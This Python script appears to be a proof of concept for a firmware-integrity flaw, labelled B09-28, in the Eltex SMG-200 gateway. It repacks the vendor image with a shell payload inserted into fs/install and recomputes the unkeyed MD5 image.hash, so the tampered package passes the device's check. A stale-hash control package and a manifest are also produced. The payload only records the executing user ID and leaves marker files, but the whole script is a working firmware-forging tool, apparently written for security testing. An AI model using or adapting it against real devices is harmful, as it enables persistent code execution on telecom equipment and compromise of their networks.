#!/usr/bin/env python3
"""B09-28 / Eltex SMG-200: build two attacker-modified firmware packages from the vendor image files.

usage: forge.py <vendor pk/image dir> <out_dir>

Both packages differ from the vendor release in exactly two places:
  * smg200_fs      -> ./fs/install carries an extra payload after the shebang
  * buildinfo      -> one extra line (it is later copied to /boot/image/buildinfo by test_firmware)

  smg200_firmware_tampered.bin             image.hash recomputed by the "attacker"
  smg200_firmware_tampered_stale_hash.bin  image.hash left at the vendor value (control)

No key, secret or vendor tooling is needed: image.hash is the plain MD5 of the image files
concatenated in C-locale sort order, exactly what `cat * | md5sum` computes in test_firmware:147.
"""
import gzip, hashlib, io, json, sys, tarfile, time
from pathlib import Path

src = Path(sys.argv[1])
out = Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)

# order of `cat * | md5sum` inside image/ with LC_ALL=C (busybox sh glob is sorted in byte order)
ORDER = ["buildinfo", "smg200_devtree", "smg200_fs", "smg200_fs_upd", "smg200_initrd", "smg200_kernel", "version"]
PAYLOAD = b"""# --- B09-28 PoC payload: inserted by the attacker, absent from the vendor package ---
echo "B09-28-PoC: attacker code executed as [$(id)] from /tmp/fs/install"
echo "B09-28-PoC: attacker code executed as [$(id)] from /tmp/fs/install" > /etc/lab_poc_marker
mkdir -p /tmp/disk/lab && cp /etc/lab_poc_marker /tmp/disk/lab/proof_after_reboot.txt
# --- end of B09-28 PoC payload ---"""
EXTRA_BUILDINFO = b"POC=B09-28-tampered-package (attacker modified)\n"


def md5(b):
    return hashlib.md5(b).hexdigest()


def tampered_fs():
    with gzip.open(src / "smg200_fs", "rb") as g:
        raw = g.read()
    tin = tarfile.open(fileobj=io.BytesIO(raw), mode="r:")
    fmt = tin.format
    buf = io.BytesIO()
    new_install = None
    with tarfile.open(fileobj=buf, mode="w", format=fmt) as tout:
        for m in tin.getmembers():
            f = tin.extractfile(m) if m.isfile() else None
            if m.name.lstrip("./") == "fs/install":
                orig = f.read()
                assert orig.startswith(b"#!/bin/sh\n"), orig[:20]
                head, rest = orig.split(b"\n", 1)
                new_install = head + b"\n" + PAYLOAD + rest
                m.size = len(new_install)
                tout.addfile(m, io.BytesIO(new_install))
            else:
                tout.addfile(m, f)
    gz = io.BytesIO()
    with gzip.GzipFile(fileobj=gz, mode="wb", mtime=0) as g:
        g.write(buf.getvalue())
    return gz.getvalue(), new_install


fs_gz, install_new = tampered_fs()
buildinfo_new = (src / "buildinfo").read_bytes() + EXTRA_BUILDINFO
files = {n: (src / n).read_bytes() for n in ORDER}
files["smg200_fs"] = fs_gz
files["buildinfo"] = buildinfo_new
assert sorted(files) == ORDER, sorted(files)

vendor_hash = (src / "image.hash").read_text().split()[0]
attacker_hash = md5(b"".join(files[n] for n in ORDER))
assert md5(b"".join((src / n).read_bytes() for n in ORDER)) == vendor_hash

MODE = {"smg200_kernel": 0o755}


def build(name, image_hash_line):
    blob = io.BytesIO()
    with gzip.GzipFile(fileobj=blob, mode="wb", mtime=0) as g:
        with tarfile.open(fileobj=g, mode="w", format=tarfile.GNU_FORMAT) as t:
            d = tarfile.TarInfo("./image/")
            d.type, d.mode, d.uid, d.gid, d.uname, d.gname = tarfile.DIRTYPE, 0o755, 1001, 1001, "eltex", "eltex"
            d.mtime = 1677832740
            t.addfile(d)
            for n in ["image.hash"] + ORDER:
                data = image_hash_line.encode() if n == "image.hash" else files[n]
                ti = tarfile.TarInfo("./image/" + n)
                ti.size, ti.mode = len(data), MODE.get(n, 0o644)
                ti.uid = ti.gid = 1001
                ti.uname = ti.gname = "eltex"
                ti.mtime = 1677832740
                t.addfile(ti, io.BytesIO(data))
    p = out / name
    p.write_bytes(blob.getvalue())
    return p


vendor_line = "%s  -\n" % vendor_hash
attacker_line = "%s  -\n" % attacker_hash
a = build("smg200_firmware_tampered_stale_hash.bin", vendor_line)
b = build("smg200_firmware_tampered.bin", attacker_line)

man = {
    "vendor_image_hash": vendor_hash,
    "attacker_image_hash": attacker_hash,
    "vendor_image_files_md5": {n: md5((src / n).read_bytes()) for n in ORDER},
    "tampered_image_files_md5": {n: md5(files[n]) for n in ORDER},
    "vendor_install_md5": None,
    "tampered_install_md5": md5(install_new),
    "tampered_buildinfo": buildinfo_new.decode(),
    "packages": {p.name: {"bytes": p.stat().st_size, "sha256": hashlib.sha256(p.read_bytes()).hexdigest()} for p in (a, b)},
}
with tarfile.open(fileobj=io.BytesIO(gzip.decompress((src / "smg200_fs").read_bytes())), mode="r:") as t:
    for m in t.getmembers():
        if m.name.lstrip("./") == "fs/install":
            man["vendor_install_md5"] = md5(t.extractfile(m).read())
(out / "manifest.json").write_text(json.dumps(man, indent=2) + "\n")
print(json.dumps(man, indent=2))
